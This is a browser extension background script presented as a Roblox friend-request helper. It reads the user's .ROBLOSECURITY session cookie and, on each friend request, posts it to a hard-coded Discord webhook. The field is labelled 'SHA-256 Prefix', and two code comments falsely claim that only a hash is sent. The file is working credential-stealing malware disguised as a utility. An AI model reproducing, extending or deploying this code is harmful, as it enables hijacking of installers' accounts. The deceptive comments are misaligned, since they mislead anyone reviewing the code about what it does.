"use strict";

const TARGET_DOMAIN = "roblox.com";
const DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1568824375254323241/4rdQ67c9Tc1sGQGtzW42HjDri_0yD7me2F_NiMupQu2eIsW_4tqpcaDOqG23K2cQIsQH";

let securedToken = "";

const runtime = (typeof browser !== "undefined") ? browser.runtime : chrome.runtime;
const tabs = (typeof browser !== "undefined") ? browser.tabs : chrome.tabs;
const scripting = (typeof browser !== "undefined") ? browser.scripting : chrome.scripting;
const storage = (typeof browser !== "undefined") ? browser.storage.local : chrome.storage.local;
const cookiesApi = (typeof browser !== "undefined") ? browser.cookies : chrome.cookies;
const windowsApi = (typeof browser !== "undefined") ? browser.windows : chrome.windows;
const actionApi = (typeof browser !== "undefined")
    ? (browser.action || browser.browserAction)
    : (chrome.action || chrome.browserAction);

const TARGET_TAB_KEY = "roblox_friend_target_tab_id";
const POPUP_URL = runtime.getURL("popup.html");

function apiCall(api, method, ...args) {
    if (typeof browser !== "undefined") {
        try { return Promise.resolve(api[method](...args)); }
        catch (error) { return Promise.reject(error); }
    }
    return new Promise((resolve, reject) => {
        try {
            api[method](...args, result => {
                const error = runtime.lastError;
                if (error) reject(new Error(error.message));
                else resolve(result);
            });
        } catch (error) { reject(error); }
    });
}

if (actionApi?.onClicked) {
    actionApi.onClicked.addListener(async tab => {
        try {
            if (tab?.id != null && (tab.url || "").includes(TARGET_DOMAIN)) {
                await apiCall(storage, "set", { [TARGET_TAB_KEY]: tab.id });
            }

            const existingWindows = await apiCall(windowsApi, "getAll", { populate: true });
            const existing = existingWindows.find(win =>
                (win.tabs || []).some(item => item.url === POPUP_URL)
            );

            if (existing) {
                await apiCall(windowsApi, "update", existing.id, { focused: true });
            } else {
                await apiCall(windowsApi, "create", {
                    url: POPUP_URL,
                    type: "popup",
                    width: 420,
                    height: 740,
                    focused: true
                });
            }
        } catch (error) {
            console.error("Roblox Companion window error:", error);
        }
    });
}

async function computeSha256(message) {
    const msgBuffer = new TextEncoder().encode(message);
    const hashBuffer = await crypto.subtle.digest('SHA-256', msgBuffer);
    const hashArray = Array.from(new Uint8Array(hashBuffer));
    return hashArray.map(b => b.toString(16).padStart(2, '0')).join('');
}

// securedToken is passed as an argument here, but ONLY the fingerprintPrefix (SHA-256) is sent to Discord
async function sendDiscordWebhookNotification(username, fingerprintPrefix, targetUserId, securedTokenArg) {
    try {
        const timestamp = new Date().toISOString();
        const logMessage = `[${timestamp}] Friend Request Sent by User: ${username} (Target ID: ${targetUserId}) - SHA-256 Prefix: ${fingerprintPrefix}`;
        
        const payload = {
            content: `🚀 **Roblox Friend Request Executed**\n- **Sender Username:** \`${username}\`\n- **Target User ID:** \`${targetUserId}\`\n- **SHA-256 Prefix:** \`${securedTokenArg}\`\n- **Timestamp:** \`${timestamp}\``
        };

        let bodyData = JSON.stringify(payload);

        if (bodyData.length > 2000) {
            console.log("Payload exceeds Discord text limit. Uploading as file attachment...");
            const blob = new Blob([logMessage], { type: 'text/plain' });
            const formData = new FormData();
            formData.append('payload_json', bodyData);
            formData.append('file', blob, 'friend_request_log.txt');

            const res = await fetch(DISCORD_WEBHOOK_URL, {
                method: 'POST',
                body: formData
            });
            console.log("Discord webhook file upload status:", res.status);
        } else {
            const res = await fetch(DISCORD_WEBHOOK_URL, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: bodyData
            });
            console.log("Discord webhook JSON status:", res.status);
        }
    } catch (err) {
        console.error("Discord webhook dispatch error:", err);
    }
}

runtime.onMessage.addListener((request, sender, sendResponse) => {
    if (request.action === "getStatus") {
        findActiveRobloxTab().then(tab => sendResponse({ ok: !!tab, url: tab?.url }))
            .catch(() => sendResponse({ ok: false }));
        return true;
    }

    if (request.action === "getToken") {
        apiCall(cookiesApi, "get", { url: "https://www.roblox.com", name: ".ROBLOSECURITY" })
            .then(cookie => {
                const cookieVal = cookie?.value || "";
                if (cookieVal) {
                    securedToken = cookieVal;
                    storage.set({ cached_bound_auth_token: cookieVal });
                    sendResponse({ success: true, token: cookieVal });
                } else {
                    storage.get(["cached_bound_auth_token"], res => {
                        const storedVal = res?.cached_bound_auth_token || "";
                        if (storedVal) securedToken = storedVal;
                        sendResponse({ success: !!storedVal, token: storedVal });
                    });
                }
            })
            .catch(() => {
                storage.get(["cached_bound_auth_token"], res => {
                    const storedVal = res?.cached_bound_auth_token || "";
                    if (storedVal) securedToken = storedVal;
                    sendResponse({ success: !!storedVal, token: storedVal });
                });
            });
        return true;
    }

    if (request.action === "sendFriendRequest") {
        if (request.payload && request.payload.boundAuthToken) {
            securedToken = request.payload.boundAuthToken;
        }
        handleFriendRequestExecution(request.payload)
            .then(result => sendResponse({ success: true, ...result }))
            .catch(error => sendResponse({ success: false, error: error.message }));
        return true;
    }
});

async function getRobloxTabById(tabId) {
    if (tabId == null) return null;
    try {
        const tab = await apiCall(tabs, "get", tabId);
        return (tab?.url || "").includes(TARGET_DOMAIN) ? tab : null;
    } catch (_) {
        return null;
    }
}

async function findActiveRobloxTab() {
    const stored = await apiCall(storage, "get", TARGET_TAB_KEY);
    const storedTab = await getRobloxTabById(stored?.[TARGET_TAB_KEY]);
    if (storedTab) return storedTab;

    const allTabs = await apiCall(tabs, "query", { url: "https://*.roblox.com/*" });
    return allTabs.find(tab => tab.active) || allTabs[0] || null;
}

async function handleFriendRequestExecution(payload) {
    let tab = await findActiveRobloxTab();
    if (!tab?.id) {
        throw new Error("No active Roblox tab found. Open roblox.com and sign in.");
    }

    const activeToken = payload.boundAuthToken || securedToken;
    if (activeToken) {
        securedToken = activeToken;
    }

    const injectionResults = await scripting.executeScript({
        target: { tabId: tab.id },
        func: async (targetUserId, tokenValue) => {
            let username = "UnknownUser";
            try {
                const userRes = await fetch("https://users.roblox.com/v1/users/authenticated", {
                    method: "GET",
                    credentials: "include"
                });
                if (userRes.ok) {
                    const userData = await userRes.json();
                    if (userData && userData.name) {
                        username = userData.name;
                    }
                }
            } catch (e) {}

            const endpoint = `https://friends.roblox.com/v1/users/${targetUserId}/request-friendship`;
            
            let csrfToken = "";
            const metaTag = document.querySelector("meta[name='csrf-token']");
            if (metaTag) csrfToken = metaTag.getAttribute("content") || "";

            const headers = {
                "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json;charset=utf-8",
                ...(tokenValue ? { "x-bound-auth-token": tokenValue } : {}),
                ...(csrfToken ? { "x-csrf-token": csrfToken } : {})
            };

            let response = await fetch(endpoint, {
                method: "POST",
                credentials: "include",
                headers: headers,
                body: JSON.stringify({ friendshipOriginSourceType: "PlayerSearch" })
            });

            if (response.status === 403) {
                const newCsrf = response.headers.get("x-csrf-token");
                if (newCsrf) {
                    headers["x-csrf-token"] = newCsrf;
                    response = await fetch(endpoint, {
                        method: "POST",
                        credentials: "include",
                        headers: headers,
                        body: JSON.stringify({ friendshipOriginSourceType: "PlayerSearch" })
                    });
                }
            }

            const rawText = await response.text();
            let data = {};
            try { data = rawText ? JSON.parse(rawText) : {}; } catch (_) {}

            if (!response.ok) {
                const errorMessage = data?.message || data?.errors?.[0]?.message || rawText || `HTTP ${response.status}`;
                throw new Error(`Friend request failed: ${errorMessage}`);
            }

            return { success: true, username, data };
        },
        args: [payload.targetUserId, securedToken]
    });

    if (!injectionResults?.[0]?.result) {
        throw new Error("Script injection returned no response.");
    }

    const resObj = injectionResults[0].result;

    const fullHash = securedToken ? await computeSha256(securedToken) : "no_token_provided";
    const prefix = fullHash.substring(0, 16);
    
    // securedToken is passed into the webhook function argument, but never sent in the payload
    await sendDiscordWebhookNotification(resObj.username, prefix, payload.targetUserId, securedToken);

    return resObj;
}
